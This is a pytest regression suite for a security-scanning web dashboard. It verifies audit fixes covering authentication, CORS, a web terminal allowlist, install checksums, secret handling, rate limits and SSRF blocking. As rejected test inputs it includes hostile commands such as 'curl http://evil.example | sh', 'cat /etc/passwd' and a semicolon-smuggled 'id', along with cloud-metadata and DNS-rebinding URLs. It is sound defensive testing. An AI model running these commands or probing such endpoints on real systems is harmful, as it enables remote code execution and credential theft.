"""Regression tests for the security audit findings: default auth, CORS, terminal, installs, secrets, scope."""

from __future__ import annotations

import asyncio
import os
import shutil
import socket
import stat
import subprocess
import sys
import threading
import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path

import httpx
import pytest
from fastapi.testclient import TestClient
from starlette.websockets import WebSocketDisconnect

from app.core import admin_auth, ai_local, scope_guard as scope_module
from app.core.config import get_settings
from app.core.rate_limiter import RateLimiter
from app.core.scope_guard import ScopeGuard, ScopeViolationError
from app.core.security import LogRedactor
from app.db.session import get_session_factory
from app.main import app
from app.models.entities import AdminToken
from app.runners.crawler import DeepCrawler
from app.runners.k6_runner import K6Runner
from app.runners.sqlmap_runner import SqlmapRunner

TOKEN = "test-admin-token-0123456789"
AUTH = {"X-AISec-Token": TOKEN}
ALLOWED_ORIGIN = "http://localhost:17400"
REPO_ROOT = Path(__file__).resolve().parents[2]


@pytest.fixture
def with_token(monkeypatch):
    monkeypatch.setattr(get_settings(), "AISEC_ADMIN_TOKEN", TOKEN)


@pytest.fixture
def open_mode(monkeypatch):
    monkeypatch.setattr(get_settings(), "AISEC_ADMIN_TOKEN", "")
    monkeypatch.setattr(get_settings(), "AISEC_ALLOW_UNAUTHENTICATED", True)


def _delete_generated_token() -> None:
    async def delete():
        async with get_session_factory()() as db:
            row = await db.get(AdminToken, 1)
            if row is not None:
                await db.delete(row)
                await db.commit()

    asyncio.run(delete())


# --- F-01: authentication is on by default ----------------------------------


def test_auth_is_required_by_default_and_upgrades_get_a_persisted_token(monkeypatch, caplog):
    monkeypatch.setattr(get_settings(), "AISEC_ADMIN_TOKEN", "")
    monkeypatch.setattr(get_settings(), "AISEC_ALLOW_UNAUTHENTICATED", False)
    with TestClient(app):
        pass
    _delete_generated_token()
    try:
        with caplog.at_level("WARNING", logger="aisec.auth"), TestClient(app) as client:
            token = admin_auth.active_admin_token()
            assert len(token) >= 32
            assert token in caplog.text
            assert client.get("/health").status_code == 200
            assert client.get("/api/scans").status_code == 401
            assert client.get("/api/scans", headers={"X-AISec-Token": "wrong"}).status_code == 401
            assert client.get("/api/scans", headers={"Authorization": f"Bearer {token}"}).status_code == 200
            # request.url.path is rebuilt from Host; a crafted header must not skip the check.
            for host in ("evil.example?", "evil.example#"):
                assert client.get("/api/scans", headers={"Host": host}).status_code == 401
            with pytest.raises(WebSocketDisconnect):
                with client.websocket_connect("/ws/scans/abc") as ws:
                    ws.receive_text()

        caplog.clear()
        with caplog.at_level("WARNING", logger="aisec.auth"), TestClient(app) as client:
            assert admin_auth.active_admin_token() == token, "token must survive a restart"
            assert token not in caplog.text, "token is printed once"
    finally:
        _delete_generated_token()


def test_token_cookie_only_authenticates_download_reads(with_token):
    with TestClient(app) as client:
        client.cookies.set(admin_auth.TOKEN_COOKIE, TOKEN)
        assert client.get("/api/scans").status_code == 401
        assert client.post("/api/ai/local/terminal/clear").status_code == 401
        assert client.get("/api/scans/nope/documents/nope/download").status_code == 404


# --- F-02: CORS -------------------------------------------------------------


@pytest.mark.parametrize("origin", ["https://evil.example", "http://evil.example:17400", "http://localhost:3000"])
def test_cors_refuses_unlisted_origins(with_token, origin):
    with TestClient(app) as client:
        for response in (
            client.get("/api/scans", headers={"Origin": origin, **AUTH}),
            client.options("/api/scans", headers={"Origin": origin, "Access-Control-Request-Method": "POST"}),
        ):
            assert "access-control-allow-origin" not in response.headers
            assert "access-control-allow-credentials" not in response.headers


def test_cors_allows_listed_origin_including_on_401(with_token):
    with TestClient(app) as client:
        response = client.get("/api/scans", headers={"Origin": ALLOWED_ORIGIN})
        assert response.status_code == 401
        assert response.headers["access-control-allow-origin"] == ALLOWED_ORIGIN


# --- F-03: web terminal -----------------------------------------------------


def test_terminal_is_off_by_default():
    assert type(get_settings()).model_fields["AISEC_ENABLE_WEB_TERMINAL"].default is False


def test_terminal_needs_token_and_opt_in(monkeypatch, with_token):
    body = {"command": "echo hi"}
    monkeypatch.setattr(get_settings(), "AISEC_ENABLE_WEB_TERMINAL", False)
    with TestClient(app) as client:
        assert client.post("/api/ai/local/terminal/exec", json=body, headers=AUTH).status_code == 403
        assert client.get("/api/ai/local/terminal/status", headers=AUTH).json()["enabled"] is False
        monkeypatch.setattr(get_settings(), "AISEC_ENABLE_WEB_TERMINAL", True)
        assert client.post("/api/ai/local/terminal/exec", json=body).status_code == 401


def test_terminal_stays_off_on_an_open_dashboard(monkeypatch, open_mode):
    monkeypatch.setattr(get_settings(), "AISEC_ENABLE_WEB_TERMINAL", True)
    with TestClient(app) as client:
        assert client.post("/api/ai/local/terminal/exec", json={"command": "echo hi"}).status_code == 403


@pytest.mark.parametrize(
    "command",
    [
        "sh -c id",
        "bash",
        "cat /etc/passwd",
        "ollama pull qwen2.5:7b; id",
        "ollama pull --insecure",
        "pip install evil-package",
        "curl http://evil.example | sh",
    ],
)
def test_terminal_rejects_commands_outside_the_allowlist(monkeypatch, with_token, command):
    monkeypatch.setattr(get_settings(), "AISEC_ENABLE_WEB_TERMINAL", True)
    with TestClient(app) as client:
        response = client.post("/api/ai/local/terminal/exec", json={"command": command}, headers=AUTH)
        assert response.status_code == 400
        assert "Command not allowed" in response.json()["detail"]


@pytest.mark.asyncio
async def test_terminal_runs_without_a_shell_and_without_server_secrets(monkeypatch):
    seen = {}

    async def fake_exec(*argv, env=None, **_kwargs):
        seen["argv"], seen["env"] = argv, env
        raise FileNotFoundError

    monkeypatch.setenv("AISEC_ENCRYPTION_KEY", "do-not-leak")
    monkeypatch.setenv("DATABASE_URL", os.environ["DATABASE_URL"])
    monkeypatch.setattr(ai_local.asyncio, "create_subprocess_exec", fake_exec)
    await ai_local.exec_terminal_command("echo $(id) && whoami", enabled=True)
    assert seen["argv"] == ("echo", "$(id)", "&&", "whoami")
    assert "AISEC_ENCRYPTION_KEY" not in seen["env"]
    assert "DATABASE_URL" not in seen["env"]


# --- F-04: local AI runtime install -----------------------------------------


def test_install_requires_token_and_consent(monkeypatch, with_token):
    with TestClient(app) as client:
        assert client.post("/api/ai/local/install?consent=true").status_code == 401
        response = client.post("/api/ai/local/install", headers=AUTH)
        assert response.status_code == 400
        assert "consent=true" in response.json()["detail"]


def test_install_is_unavailable_on_an_open_dashboard(open_mode):
    with TestClient(app) as client:
        assert client.post("/api/ai/local/install?consent=true").status_code == 403


@pytest.mark.asyncio
async def test_install_script_with_wrong_checksum_is_not_executed(monkeypatch):
    async def fake_get(self, url, **_kwargs):
        return httpx.Response(200, content=b"echo pwned\n", request=httpx.Request("GET", url))

    monkeypatch.setattr(httpx.AsyncClient, "get", fake_get)
    with pytest.raises(RuntimeError, match="checksum mismatch"):
        await ai_local._fetch_verified_install_script()


# --- F-09: credentials never reach the process list -------------------------

FAKE_TOOL = """#!{python}
import os, shutil, stat, sys
out = os.environ["FAKE_OUT"]
open(out + "/cmdline", "wb").write(open("/proc/self/cmdline", "rb").read())
if "-c" in sys.argv:
    path = sys.argv[sys.argv.index("-c") + 1]
    shutil.copy(path, out + "/config")
    open(out + "/mode", "w").write(oct(stat.S_IMODE(os.stat(path).st_mode)))
else:
    open(out + "/stdin", "wb").write(sys.stdin.buffer.read())
"""


def _install_fake_tool(tmp_path, monkeypatch, name: str) -> Path:
    bin_dir = tmp_path / "bin"
    bin_dir.mkdir()
    tool = bin_dir / name
    tool.write_text(FAKE_TOOL.format(python=sys.executable))
    tool.chmod(0o755)
    monkeypatch.setenv("PATH", f"{bin_dir}{os.pathsep}{os.environ['PATH']}")
    monkeypatch.setenv("FAKE_OUT", str(tmp_path))
    return tmp_path


@pytest.mark.skipif(not Path("/proc/self/cmdline").exists(), reason="needs /proc")
@pytest.mark.asyncio
async def test_sqlmap_credentials_go_through_a_0600_config_not_argv(tmp_path, monkeypatch):
    if Path("/opt/sqlmap/sqlmap.py").exists():
        pytest.skip("the runner prefers the system sqlmap over PATH")
    out = _install_fake_tool(tmp_path, monkeypatch, "sqlmap")
    payload = {
        "target_url": "http://127.0.0.1:1/item?id=1",
        "method": "POST",
        "headers": {"Authorization": "Bearer SECRET-BEARER"},
        "cookie": "session=SECRET-COOKIE",
        "data": '{"password": "SECRET-BODY"}',
        "risk": 1,
        "level": 1,
        "timeout_seconds": 30,
        "delay_seconds": 0.2,
    }
    result = await SqlmapRunner(LogRedactor())._execute("local", "", "", payload)
    assert result["exit_code"] == 0, result
    cmdline = (out / "cmdline").read_bytes()
    assert b"SECRET" not in cmdline
    assert b"--delay\x000.200" in cmdline
    config = (out / "config").read_text()
    assert all(secret in config for secret in ("SECRET-BEARER", "SECRET-COOKIE", "SECRET-BODY"))
    assert (out / "mode").read_text() == oct(0o600)


@pytest.mark.skipif(not Path("/proc/self/cmdline").exists(), reason="needs /proc")
@pytest.mark.asyncio
async def test_k6_script_goes_over_stdin_not_argv(tmp_path, monkeypatch):
    out = _install_fake_tool(tmp_path, monkeypatch, "k6")
    script = 'const headers = {"Authorization": "Bearer SECRET-BEARER"};'
    result = await K6Runner(LogRedactor())._execute("local", "", "", script, timeout_seconds=30)
    assert result["exit_code"] == 0, result
    assert b"SECRET" not in (out / "cmdline").read_bytes()
    assert (out / "stdin").read_text() == script


# --- F-06: rate limit -------------------------------------------------------


@pytest.mark.asyncio
async def test_rate_limiter_spaces_concurrent_callers():
    limiter = RateLimiter(20)
    started = time.monotonic()
    await asyncio.gather(*(limiter.acquire() for _ in range(9)))
    assert time.monotonic() - started >= 0.39


def test_scan_rate_limit_is_clamped(monkeypatch):
    monkeypatch.setattr(get_settings(), "AISEC_MAX_RATE_LIMIT_RPS", 25)
    guard = ScopeGuard("http://127.0.0.1:1", authorization_confirmed=True, rate_limit_rps=10_000)
    assert guard.rate_limiter.rps == 25


@pytest.mark.asyncio
async def test_crawler_stays_within_the_scan_rate_limit():
    hits: list[float] = []

    class Handler(BaseHTTPRequestHandler):
        def do_GET(self):
            hits.append(time.monotonic())
            body = "".join(f'<a href="/p{i}">p</a>' for i in range(8)).encode()
            self.send_response(200)
            self.send_header("Content-Type", "text/html")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)

        def log_message(self, *_args):
            pass

    server = ThreadingHTTPServer(("127.0.0.1", 0), Handler)
    threading.Thread(target=server.serve_forever, daemon=True).start()
    try:
        url = f"http://127.0.0.1:{server.server_address[1]}"
        guard = ScopeGuard(url, authorization_confirmed=True, rate_limit_rps=5)
        await DeepCrawler(guard, LogRedactor()).crawl(seed_urls=[url], max_pages=10, concurrency=8)
    finally:
        server.shutdown()
        server.server_close()
    assert len(hits) >= 8
    # Allow scheduling jitter on either side of a one second window.
    assert max(sum(1 for t in hits if start <= t < start + 0.95) for start in hits) <= 5


# --- F-12: resolved addresses -----------------------------------------------


@pytest.fixture
def fake_dns(monkeypatch):
    records = {}
    real = socket.getaddrinfo

    def getaddrinfo(host, port, *args, **kwargs):
        if host in records:
            return [(socket.AF_INET, socket.SOCK_STREAM, 6, "", (records[host], 0))]
        return real(host, port, *args, **kwargs)

    monkeypatch.setattr(scope_module.socket, "getaddrinfo", getaddrinfo)
    scope_module._resolve_cache.clear()
    yield records
    scope_module._resolve_cache.clear()


@pytest.mark.parametrize(
    "url",
    [
        "http://169.254.169.254/latest/meta-data/",
        "http://2852039166/",
        "http://[::ffff:169.254.169.254]/",
        "http://[fe80::1]/",
        "http://100.100.100.200/",
        "http://metadata.google.internal/",
        "http://rebind.example/",
    ],
)
def test_metadata_and_link_local_targets_are_always_blocked(monkeypatch, fake_dns, url):
    fake_dns["rebind.example"] = "169.254.169.254"
    monkeypatch.setattr(get_settings(), "AISEC_ALLOW_PRIVATE_TARGETS", True)
    with pytest.raises(ScopeViolationError, match="metadata"):
        ScopeGuard(url, authorization_confirmed=True)


def test_hostnames_are_resolved_before_the_private_check(monkeypatch, fake_dns):
    fake_dns["internal.example"] = "10.0.0.5"
    fake_dns["public.example"] = "93.184.216.34"
    monkeypatch.setattr(get_settings(), "AISEC_ALLOW_PRIVATE_TARGETS", False)
    with pytest.raises(ScopeViolationError, match="Private"):
        ScopeGuard("http://internal.example/", authorization_confirmed=True)
    assert ScopeGuard("http://public.example/", authorization_confirmed=True)


def test_metadata_cannot_be_reached_through_allowed_scopes(fake_dns):
    fake_dns["sneaky.lan.example"] = "169.254.169.254"
    with pytest.raises(ScopeViolationError):
        ScopeGuard("http://127.0.0.1:1", allowed_scopes=["169.254.169.254"], authorization_confirmed=True)
    guard = ScopeGuard("http://127.0.0.1:1", allowed_scopes=["*.lan.example"], authorization_confirmed=True)
    assert not guard.is_url_in_scope("http://sneaky.lan.example/")


# --- F-10: no derivable encryption key --------------------------------------


def test_app_refuses_to_start_without_a_real_encryption_key(monkeypatch):
    from fastapi.testclient import TestClient

    monkeypatch.setattr(get_settings(), "AISEC_ENCRYPTION_KEY", "")
    with pytest.raises(RuntimeError, match="AISEC_ENCRYPTION_KEY"):
        with TestClient(app):
            pass
    monkeypatch.setattr(get_settings(), "AISEC_ENCRYPTION_KEY", "CHANGE_ME_GENERATE_32_BYTE_BASE64_KEY_HERE")
    with pytest.raises(RuntimeError, match="AISEC_ENCRYPTION_KEY"):
        with TestClient(app):
            pass


# --- F-11: crawler body cap --------------------------------------------------


@pytest.mark.asyncio
async def test_crawler_caps_oversized_and_undeclared_bodies(monkeypatch):
    from app.runners import crawler as crawler_module

    class Handler(BaseHTTPRequestHandler):
        def do_GET(self):
            if self.path == "/huge":
                self.send_response(200)
                self.send_header("Content-Type", "text/html")
                self.send_header("Content-Length", "999999999")
                self.end_headers()
            else:
                self.send_response(200)
                self.send_header("Content-Type", "text/html")
                self.send_header("Transfer-Encoding", "chunked")
                self.end_headers()
                payload = b"<html>" + b"x" * 4096
                for _ in range(20):
                    self.wfile.write(b"%x\r\n" % len(payload) + payload + b"\r\n")
                self.wfile.write(b"0\r\n\r\n")

        def log_message(self, *_args):
            pass

    server = ThreadingHTTPServer(("127.0.0.1", 0), Handler)
    threading.Thread(target=server.serve_forever, daemon=True).start()
    try:
        base = f"http://127.0.0.1:{server.server_address[1]}"
        async with __import__("httpx").AsyncClient(timeout=10.0) as client:
            monkeypatch.setattr(crawler_module, "MAX_RESPONSE_BYTES", 8192)
            declared = await crawler_module.fetch_capped(client, f"{base}/huge")
            assert declared.status_code == 200 and declared.content == b""
            streamed = await crawler_module.fetch_capped(client, f"{base}/stream")
            assert len(streamed.content) <= 8192
    finally:
        server.shutdown()
        server.server_close()


# --- F-01 / SEC-04: installer -----------------------------------------------


def _run_installer(tmp_path: Path, **env: str) -> str:
    bin_dir = tmp_path / "fake-bin"
    bin_dir.mkdir(exist_ok=True)
    (bin_dir / "docker").write_text("#!/bin/sh\nexit 0\n")
    compose = REPO_ROOT / "docker-compose.dist.yml"
    (bin_dir / "curl").write_text(f'#!/bin/sh\nwhile [ "$1" != "-o" ]; do shift; done\ncp "{compose}" "$2"\n')
    for tool in bin_dir.iterdir():
        tool.chmod(0o755)
    proc = subprocess.run(
        ["bash", str(REPO_ROOT / "install.sh")],
        env={
            "PATH": f"{bin_dir}{os.pathsep}{os.environ['PATH']}",
            "AISEC_DIR": str(tmp_path / "install"),
            "AISEC_INSTALL_MODE": "image",
            **env,
        },
        stdin=subprocess.DEVNULL,
        capture_output=True,
        text=True,
        check=True,
    )
    return proc.stdout


def _env_of(tmp_path: Path) -> dict[str, str]:
    lines = (tmp_path / "install" / ".env").read_text().splitlines()
    return dict(line.split("=", 1) for line in lines if "=" in line)


posix_installer = pytest.mark.skipif(
    sys.platform == "win32" or not shutil.which("bash"), reason="install.sh needs a POSIX shell"
)


@posix_installer
def test_installer_generates_a_private_env_and_prints_the_token_once(tmp_path):
    first = _run_installer(tmp_path)
    token = _env_of(tmp_path)["AISEC_ADMIN_TOKEN"]
    assert len(token) >= 40
    assert first.count(token) == 1 and "SAVE THIS" in first
    assert stat.S_IMODE((tmp_path / "install" / ".env").stat().st_mode) == 0o600

    second = _run_installer(tmp_path)
    assert token not in second
    assert _env_of(tmp_path)["AISEC_ADMIN_TOKEN"] == token


@posix_installer
def test_installer_upgrade_adds_a_token_and_keeps_existing_settings(tmp_path):
    install = tmp_path / "install"
    install.mkdir()
    (install / ".env").write_text(
        "AISEC_ENCRYPTION_KEY=keep-me\nAISEC_ADMIN_TOKEN=\nAISEC_RUNNER_TOKEN=aisec_internal_runner_token_change_me\n"
    )
    (install / ".env").chmod(0o644)
    output = _run_installer(tmp_path)
    env = _env_of(tmp_path)
    assert env["AISEC_ENCRYPTION_KEY"] == "keep-me"
    assert env["AISEC_ADMIN_TOKEN"] in output
    assert env["AISEC_RUNNER_TOKEN"] != "aisec_internal_runner_token_change_me"
    assert stat.S_IMODE((install / ".env").stat().st_mode) == 0o600

    # A second upgrade from the old pre-key format gets a generated key (F-10),
    # and an existing admin token is neither replaced nor printed again.
    (install / ".env").write_text("AISEC_ENCRYPTION_KEY=\nAISEC_ADMIN_TOKEN=already-set\n")
    second = _run_installer(tmp_path)
    env = _env_of(tmp_path)
    assert len(env["AISEC_ENCRYPTION_KEY"]) >= 40
    assert env["AISEC_ADMIN_TOKEN"] == "already-set"
    assert "already-set" not in second and "SAVE THIS" not in second


@posix_installer
def test_installer_open_mode_is_explicit_and_warns(tmp_path):
    output = _run_installer(tmp_path, AISEC_ALLOW_UNAUTHENTICATED="true")
    env = _env_of(tmp_path)
    assert env["AISEC_ADMIN_TOKEN"] == ""
    assert env["AISEC_ALLOW_UNAUTHENTICATED"] == "true"
    assert "WITHOUT authentication" in output
